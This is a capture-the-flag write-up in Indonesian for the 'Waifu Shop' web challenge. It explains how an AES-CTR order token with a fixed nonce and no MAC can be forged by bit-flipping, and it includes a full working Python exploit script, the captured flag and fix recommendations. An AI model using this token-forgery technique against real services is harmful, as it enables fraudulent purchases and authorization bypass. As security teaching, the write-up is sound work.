# Waifu Shop (536) - Writeup

## Ringkasan Challenge

Deskripsi:

> The limited Celestial Waifu preorder is sold out, but the shop still lets guests issue sealed checkout receipts.

Target URL: `https://waifu-shop.cbd2026.cloud/`

Tujuan: mendapatkan akses claim preorder item terbatas (`celestial_waifu`) dan mengambil flag.

Flag:

`CBC{enterprise_is_min333_4d0b8a}`

---

## Analisis Source Code

Bagian penting di [`app.py`](c:/projekan/hack-web2/waifu-shop/app.py):

1. Token order dibuat dari query-string:

```python
body = '&'.join(f'{k}={v}' for k, v in fields.items()).encode()
```

2. Token dienkripsi dengan AES-CTR:

```python
cipher = AES.new(KEY, AES.MODE_CTR, nonce=NONCE)
return cipher.encrypt(data)
```

3. `KEY` dan `NONCE` dibuat sekali saat server start:

```python
KEY = os.urandom(16)
NONCE = os.urandom(8)
```

4. Syarat dapat flag di endpoint `/claim`:

```python
if order_data.get('item') == 'celestial_waifu' and order_data.get('price') == '000000':
    return render_template('result.html', ok=True, title='Preorder secured', message=FLAG)
```

---

## Kerentanan

Mode CTR bersifat **malleable**: kita bisa mengubah plaintext hasil dekripsi dengan melakukan bit-flip pada ciphertext, tanpa tahu key.

Karena token order tidak dilindungi MAC/signature (hanya encrypt), attacker bisa:

1. Buat order legal (mis. `enterprise_gold`)
2. Ambil `order_token`
3. Hitung XOR delta antara plaintext lama dan plaintext target
4. Terapkan delta ke ciphertext
5. Kirim token modifikasi ke `/claim`

---

## Kenapa pilih `enterprise_gold`?

Nilai `item`:

- `enterprise_gold` (15 karakter)
- `celestial_waifu` (15 karakter)

Panjang sama -> memudahkan replace in-place pada stream CTR tanpa geser struktur query string.

---

## Plaintext Lama vs Target

Plaintext awal token order:

`item=enterprise_gold&price=004800&buyer=guest&ship=standard`

Plaintext target:

`item=celestial_waifu&price=000000&buyer=guest&ship=standard`

Yang diubah:

- `enterprise_gold` -> `celestial_waifu`
- `004800` -> `000000`

---

## Exploit Script (PoC)

```python
import base64
import re
import urllib3
import requests

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

BASE = "https://waifu-shop.cbd2026.cloud"
s = requests.Session()

# 1) Buat order valid
r = s.post(BASE + "/order", data={"item": "enterprise_gold"}, verify=False, timeout=15)
token = re.search(r'name="order_token" value="([^"]+)"', r.text).group(1)

# 2) Siapkan plaintext lama & target
old = b"item=enterprise_gold&price=004800&buyer=guest&ship=standard"
new = b"item=celestial_waifu&price=000000&buyer=guest&ship=standard"

# 3) Decode token -> ciphertext bytes
ct = bytearray(base64.urlsafe_b64decode(token + "=" * (-len(token) % 4)))

# 4) Bit-flip: C' = C ^ old ^ new
for i, (a, b) in enumerate(zip(old, new)):
    ct[i] ^= a ^ b

# 5) Encode ulang token modifikasi
forged = base64.urlsafe_b64encode(bytes(ct)).decode().rstrip("=")

# 6) Claim flag
r2 = s.post(BASE + "/claim", data={"order_token": forged}, verify=False, timeout=15)
print(r2.text)
```

Catatan: server memakai sertifikat self-signed, jadi PoC pakai `verify=False`.

---

## Dampak

Attacker dapat memalsukan isi order yang seharusnya tidak bisa dibeli (item sold out/premium) hanya dengan memodifikasi token.

---

## Rekomendasi Perbaikan

1. Jangan gunakan encryption-only untuk token yang berisi data otorisasi.
2. Gunakan AEAD (`AES-GCM` / `ChaCha20-Poly1305`) atau HMAC terpisah untuk integrity.
3. Jika tetap CTR/CBC, wajib tambahkan signature/MAC dan verifikasi sebelum parse.
4. Hindari fixed nonce pada stream mode untuk token lintas request.

